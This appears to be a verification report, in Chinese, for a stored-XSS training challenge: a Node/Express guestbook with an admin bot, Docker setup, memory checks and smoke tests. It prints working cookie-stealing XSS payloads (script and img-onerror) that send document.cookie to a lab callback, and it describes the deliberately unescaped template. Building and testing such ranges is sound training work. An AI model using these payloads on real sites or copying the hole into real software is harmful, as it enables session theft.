# xss-node-express 验证报告

> 验证日期：2026-12-29（Asia/Shanghai）
> 验证对象：`challenges/xss-node-express`（存储型 XSS，纯留言板靶场页面，浅色简洁风格，按《调度需求文档》交付）
> 结论：**全部通过**。真实无头 Chromium 管理员机器人在 256MB 内存限制下稳定运行，存储型 XSS 成功窃取管理员 Cookie 中的 flag，`/verify` 通关正常，自定义 FLAG 双实例隔离正常。

## 1. 环境

| 项目 | 版本 / 值 |
|---|---|
| 宿主机 | Windows 11，工作目录 `C:\Users\吴江涛\Documents\Web安全靶场-题目A` |
| Docker | 29.10.2（Docker Desktop，Linux 容器） |
| Docker Compose | v5.8.1 |
| 镜像基础 | `node:20-bookworm-slim`（Debian GNU/Linux 12 bookworm） |
| 容器内运行环境 | Node.js **20.20.2**；Nginx **1.22.1**；Chromium **150.0.7871.100**（Debian 包）；Express 4.21.2；EJS 3.1.10；puppeteer-core 24.43.1 |
| 管理员机器人 UA | `Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) HeadlessChrome/150.0.0.0 Safari/537.36` |
| 测试 / 截图 | Python 3.14（仅标准库）；Microsoft Edge Headless 159（Playwright-core 驱动，视口 1440×1000，zh-CN） |

## 2. 镜像构建

- 最终镜像：`cns-range/xss-node-express:latest`，**1.36GB**（包含 Chromium 及依赖、Nginx、npm 生产依赖、应用源码）。
- 构建过程经历了两次环境问题并已解决：
  1. 首次 apt 从 `bookworm-security` 下载 Chromium 大包过慢且被暂停中断 → Dockerfile 改为 `apt-get install -t bookworm` 从主仓库选择 Chromium 150/Nginx 1.22，且带 5 次重试。
  2. Docker Desktop 重启后仍残留手工 HTTP 代理 `http://127.0.0.1:7897`，但 Clash Verge 未运行，导致构建容器无法出网 → 将 Docker Desktop 代理模式改为 `system`（跟随系统，备份原配置到 `_backup/docker-settings-store-20261229-171752.json`），容器内 `apt-get update` 直连成功。
- 之后 `docker compose --progress plain build` 成功（`BUILD_EXIT=0`，`npm ci` 178 个包）。
- 修改 `src/app.js` 一行日志文案后再次 `docker compose build` 使用缓存成功重建。

## 3. 启动与资源验证

`docker compose up -d --no-build`：

```text
Network xss-node-express_default Created
Container xss-node-express-app-1 Created
Container xss-node-express-app-1 Started
```

启动日志：

```text
[entrypoint] starting Express app on 127.0.0.1:3001 (flag injected, admin bot true)...
[entrypoint] starting Nginx reverse proxy on 0.0.0.0:3000 ...
[xss] Express app listening on 127.0.0.1:3001 (admin bot enabled)
```

`GET http://127.0.0.1:3000/healthz`（经 Nginx 反代）→ `200 {"status":"UP","app":"UP"}`；`docker compose ps` → `Up 8 seconds (healthy)`，端口 `0.0.0.0:3000->3000/tcp`。

进程与用户（`docker top xss-node-express-app-1`）：

```text
USER  PID   PPID  RSS(KB)  COMMAND
1000  7725  7701  3368     entrypoint.sh
1000  7766  7725  75736    node
1000  7767  7725  6712     nginx
1000  7770  7767  3444     nginx
```

内存（cgroup v2，限制 268,435,456 字节 = 256MiB）：

| 时点 | memory.peak（字节） | 约合 | 说明 |
|---|---|---|---|
| 最终版（纯留言板页面改版后）运行新版冒烟测试 + 浏览器截图流程 | **225,894,400** | **215.4 MiB** | 最终版实测最高值，占上限约 84.1%，仍余约 40.6MiB |
| 改版前多轮机器人运行（含 `<script>` 与 `<img onerror>` 两种 payload）后 | 222,486,528 | 212.2 MiB | 历史参考值 |
| 改版前重启后运行完整冒烟测试 | 198,643,712 | 189.4 MiB | 历史参考值 |
| 改版前实例 B（自定义 FLAG） | 186,036,224 | 177.4 MiB | 见第 5 节（改版前实测） |
| 机器人关闭后空闲 | `docker stats` 约 33~41MiB | — | 无浏览器常驻 |

`/sys/fs/cgroup/memory.events` 全程：

```text
low 0
high 0
max 0
oom 0
oom_kill 0
oom_group_kill 0
```

即从未触达 256MiB 上限、无 OOM。

## 4. 端到端攻击链（最终版镜像）

### 4.1 冒烟测试

命令：

```powershell
python scripts\smoke_test.py --base-url http://127.0.0.1:3000 --expected-flag "flag{dev_xss_node_express_2026}"
```

页面收敛改版重新构建镜像并重建容器后，结果 **20/20 通过，退出码 0**：

```text
[PASS] healthz returns 200 UP | HTTP 200 {"status":"UP","app":"UP"}
[PASS] home page renders a plain guestbook with seeded comment | HTTP 200 bytes=2794
[PASS] home page contains no challenge hints, nav shortcuts or flag form | only guestbook form and comments are rendered
[PASS] public home page does not contain flag | no flag in HTML
[PASS] health endpoint does not leak flag | no flag in health JSON
[PASS] callback inbox is reachable | HTTP 200
[PASS] unauthenticated /api/me is 401 | HTTP 401 {"error":"未登录或会话已过期"}
[PASS] admin login page is reachable | HTTP 200
[PASS] /verify rejects wrong flag | HTTP 200 {"passed":false}
[PASS] /verify treats missing flag as not passed | HTTP 200 {"passed":false}
[INFO] baseline: collections=0 bot_runs=0 state=idle
[PASS] comment form accepts stored XSS payload (302) | HTTP 302 Location=/?posted=1#comments
[PASS] payload is stored and rendered raw via EJS <%- %> | raw <script>fetch('/collect?...')</script> found in HTML
[PASS] payload persisted in comments store | comments=2
[PASS] admin bot (headless Chromium) visited the board | state=done runs=1 lastError=None
[PASS] XSS exfiltrated admin cookie to /collect | callback=admin_flag=flag{dev_xss_node_express_2026}
[PASS] extracted admin_flag is non-empty | flag=flag{dev_xss_node_express_2026}
[PASS] extracted flag equals expected injected flag | expected=flag{dev_xss_node_express_2026} extracted=flag{dev_xss_node_express_2026}
[PASS] inbox page displays captured admin cookie | HTTP 200
[PASS] /verify accepts flag extracted via XSS | HTTP 200 {"passed":true}
[PASS] HttpOnly session cookie is not exposed to document.cookie | only non-HttpOnly admin_flag is readable
=== RESULT: 20/20 checks passed, 0 failed ===
```

完整输出见 [`smoke-test-output.txt`](smoke-test-output.txt)（`=== RESULT: 20/20 checks passed, 0 failed ===`）。其中新增的“纯留言板”断言确认首页 HTML 不包含 `存储型 XSS`、`题目描述`、`查看提示`、`提交 Flag`、`verifyForm`、`回调收件箱`、`/inbox`、`/login`、`/collect`、`管理员审核` 等提示、导航或表单；模板中的开发注释也已移除。

机器人执行日志：

```text
[xss] comment #2 stored (78 bytes), bot visit scheduled
[xss] callback #1 received from 127.0.0.1
[bot] admin reviewed comment #2 (cookies issued: sid, admin_flag)
```

### 4.2 第二种 payload（事件处理器）

通过 `POST /api/comments` 提交：

```html
<img src=x onerror="fetch('/collect?data=' + encodeURIComponent(document.cookie))">
```

结果：`bot done=True runs=2 lastCommentId=3 error=`，收件箱新增回调，最新内容：

```text
admin_flag=flag{dev_xss_node_express_2026}
```

说明 `<img onerror>` 变体同样真实执行。由于存储型 XSS 会在每次管理员访问时重新执行所有历史 payload，本次访问同时再次触发了第一次的 `<script>`，因此回调记录数增加 2 条，属预期行为。

### 4.3 真实浏览器流程与截图

页面改版后重启容器到干净状态，用 Microsoft Edge 无头浏览器实际访问 `http://127.0.0.1:3000` 截图（改版后首页已无任何内联 JS，仅留言板表单；机器人仍真实执行存储型脚本）：

1. 打开首页 → [`01-guestbook-home.png`](01-guestbook-home.png)（1440×1000）：标题「留言板」，页面只有顶栏品牌、发布留言表单（昵称、留言内容、发布留言按钮）和 1 条板主种子留言；没有题面、分值、标签、Hint、Flag 提交框、回调入口导航或管理员审核状态。
2. 通过页面表单提交 `attacker` 的留言：
   ```html
   <p>今天也要加油！</p><script>if(document.cookie)fetch('/collect?data=' + encodeURIComponent(document.cookie))</script>
   ```
   （`<p>` 为可见的正常留言文本；`<script>` 不显示文字但被存储。`if(document.cookie)` 守卫使普通无 Cookie 访客不产生空回调，仅管理员回传）。页面跳回后仅提示“留言已发布。”，无审核状态条；通过 `/api/bot/status` 确认机器人已访问（`runs=1 state=done lastError=null`） → [`02-guestbook-after-post.png`](02-guestbook-after-post.png)（1440×1000）。
3. 直接访问 `/inbox`（首页不链接该页面）→ 仅一条回调 #1：
   ```text
   admin_flag=flag{dev_xss_node_express_2026}
   User-Agent: ... HeadlessChrome/150.0.0.0 Safari/537.36
   ```
   → [`03-callback-inbox.png`](03-callback-inbox.png)（1440×1000）。
4. 页面已无「提交 Flag」表单；调用 `POST /verify {"flag":"flag{dev_xss_node_express_2026}"}` 返回 `200 {"passed":true}`，证明仍可由 `fd` 平台「提交 Flag」调用校验。

## 5. 自定义 FLAG 双实例隔离

实例 A（默认项目，宿主端口 3000，开发 flag `flag{dev_xss_node_express_2026}`）运行期间：

```powershell
$env:FLAG = 'flag{custom-xss-instance-b-8e2f4d90}'
$env:HOST_PORT = '13000'
docker compose -p xss-custom up -d --no-build
```

结果：

| 检查 | 实际结果 |
|---|---|
| 两个实例并存 | `xss-node-express-app-1`（A，3000，healthy）与 `xss-custom-app-1`（B，`0.0.0.0:13000->3000/tcp`，healthy）同时运行 |
| 实例 B 启动 | 约 1 秒内 `/healthz` 200（镜像与依赖已就绪） |
| B 提交 XSS 并触发机器人 | `B bot runs=1 state=done error=` |
| B 回调收件箱 | `admin_flag=flag{custom-xss-instance-b-8e2f4d90}`（不是默认值，说明从 `FLAG` 注入到管理员 Cookie） |
| B `/verify` 自定义 flag | `{"passed":true}` |
| B `/verify` 开发默认 flag | `{"passed":false}` |
| A `/verify` B 的自定义 flag | `{"passed":false}` |
| B 峰值内存 | `memory.peak=186036224` 字节 ≈177.4MiB；`memory.events` 全 0；无 OOM |
| 清理 | `docker compose -p xss-custom down` 成功，实例 A 保持 healthy |

这验证了调度核心要求「每实例独立注入 flag、不写死、不串用」。

## 6. 重启验证

- 执行 `docker compose restart` 后约数秒内恢复 `healthy`。
- 管理员密码在 entrypoint 每次启动时重新随机生成，Node 应用与机器人共享同一环境变量；重启后再次运行完整冒烟测试 **20/20 通过**，说明机器人使用新密码仍能登录并触发 XSS。
- 内存中的留言/回调/机器人状态在重启后清空，重新从种子留言开始；flag 仍由当前 `FLAG` 注入并写入管理员 Cookie。
- 页面收敛为纯留言板并移除模板注释后重建最终镜像：首页无任何提示/导航/Flag 表单，提交带可见文本 + 守卫脚本的留言后机器人完成访问，收件箱仅一条管理员回传，`/verify` 接口返回 `passed:true`。

## 7. 验证结论

对照《场景清单与技术栈矩阵》与《调度需求文档》对场景 #2 的要求：

- [x] 漏洞应用源码：独立编写的 Node.js / Express + EJS 留言板，存储型 XSS 位于 `views/index.ejs` 的 `<%- comment.content %>`
- [x] 技术栈：Node.js + Express + EJS + Nginx 反代 + 无头 Chromium 管理员机器人
- [x] flag 位置：管理员 Cookie `admin_flag`，值来自环境变量 `FLAG`，管理员密码每次随机
- [x] 攻击路径：留言保存 → 管理员机器人真实浏览器访问执行 → `document.cookie` 回传 `/collect` → `/inbox` 查看
- [x] 通关验证：`POST /verify` 正确/错误/缺失均验证；`fd` 平台「提交 Flag」通过该接口校验；靶场页面不内置 Flag 表单
- [x] Dockerfile、docker-compose.yml、meta.json、flag.txt 齐全，单容器、非 root、256MB 限制最终版实测峰值 215.4MiB 无 OOM
- [x] 自动化冒烟测试 20/20（含“首页仅留言板且无提示/表单”断言）
- [x] 双实例自定义 FLAG 隔离验证通过
- [x] 浅色简洁纯留言板页面（与 SQL 场景风格统一）+ 真实浏览器截图 3 张
- [x] 已同步至 `fd/challenges/xss-node-express/`，平台扫描 `ready: true`（`fd` 调度服务尚未接入，无法从 fd 页面启动实例）
